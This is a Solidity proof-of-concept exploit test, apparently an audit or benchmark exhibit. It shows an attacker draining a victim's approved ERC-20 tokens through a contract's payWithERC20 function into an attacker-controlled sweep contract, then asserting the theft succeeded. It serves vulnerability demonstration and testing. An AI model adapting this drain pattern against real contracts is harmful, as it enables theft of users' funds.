// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IERC20Like_442_L01_r1 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
}

contract DrainRecipient_442_L01_r1 {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }

    function sweep(address token) external {
        require(msg.sender == owner, "not owner");
        IERC20Like_442_L01_r1 t = IERC20Like_442_L01_r1(token);
        uint256 bal = t.balanceOf(address(this));
        require(t.transfer(owner, bal), "transfer failed");
    }
}

contract Exploit_442_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xB0B;
        address attacker = vm.addr(pk);
        address victim = address(0xBEEF);
        DrainRecipient_442_L01_r1 recipient = new DrainRecipient_442_L01_r1(attacker);

        _victim(victim);
        _attacker(attacker);
        _attacker(address(recipient));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        uint256 amount = 1000e18;
        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, address(recipient));

        vm.prank(attacker);
        recipient.sweep(address(mockToken));

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not receive drained tokens");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds tokens");
    }
}
